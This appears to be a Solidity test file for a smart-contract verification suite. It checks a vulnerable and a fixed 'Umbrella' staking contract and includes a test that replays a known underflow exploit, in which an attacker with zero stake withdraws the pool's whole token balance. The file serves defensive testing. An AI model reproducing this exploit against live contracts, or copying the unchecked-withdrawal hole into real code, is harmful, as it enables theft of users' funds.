// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {UmbrellaVuln, UmbrellaFixed} from "../../src/overflow/Umbrella.sol";
import {MockERC20} from "../../src/overflow/MockERC20.sol";

/// Property: a staker can never withdraw more staking tokens than it has staked.
/// Known exploit (block 14421983): attacker with _balances = 0 calls withdraw(8792873290680252648282)
///   and receives that many UniLP tokens (the pool's whole balance).
contract UmbrellaTest is Test {
    function _check(
        UmbrellaVuln s,
        MockERC20 token,
        address user,
        uint256 bal,
        uint256 total,
        uint256 pool,
        uint256 rate,
        uint256 rpts,
        uint256 paid,
        uint32 pf,
        uint32 lut,
        uint256 amount
    ) internal {
        vm.assume(user != address(s) && user != address(0));
        vm.assume(bal <= total && total <= pool); // consistent, solvent starting state
        s.init(user, bal, total, rate, rpts, paid, pf, lut);
        token.mint(address(s), pool);

        uint256 before = token.balanceOf(user);
        vm.prank(user);
        s.withdraw(amount);
        uint256 received = token.balanceOf(user) - before;
        assert(received <= bal);
    }

    function check_umbrella_vuln(
        address user,
        uint256 bal,
        uint256 total,
        uint256 pool,
        uint256 rate,
        uint256 rpts,
        uint256 paid,
        uint32 pf,
        uint32 lut,
        uint256 amount
    ) public {
        MockERC20 token = new MockERC20();
        _check(new UmbrellaVuln(address(token)), token, user, bal, total, pool, rate, rpts, paid, pf, lut, amount);
    }

    function check_umbrella_fixed(
        address user,
        uint256 bal,
        uint256 total,
        uint256 pool,
        uint256 rate,
        uint256 rpts,
        uint256 paid,
        uint32 pf,
        uint32 lut,
        uint256 amount
    ) public {
        MockERC20 token = new MockERC20();
        _check(new UmbrellaFixed(address(token)), token, user, bal, total, pool, rate, rpts, paid, pf, lut, amount);
    }

    function test_umbrella_exploit() public {
        MockERC20 token = new MockERC20();
        UmbrellaVuln s = new UmbrellaVuln(address(token));
        address victim = address(0x51C71);
        address attacker = address(0x1751E3E1aaF1A3E7b973C889b7531F43Fc59F7D0);
        uint256 staked = 8_792_873_290_680_252_648_282;
        s.init(victim, staked, staked, 0, 0, 0, 0, 0); // the victims' stake is the pool's whole balance
        token.mint(address(s), staked);
        vm.prank(attacker);
        s.withdraw(staked); // attacker has 0 staked
        assertEq(token.balanceOf(attacker), staked);
        assertEq(s.balanceOf(attacker), type(uint256).max - staked + 1); // wrapped stake
    }
}
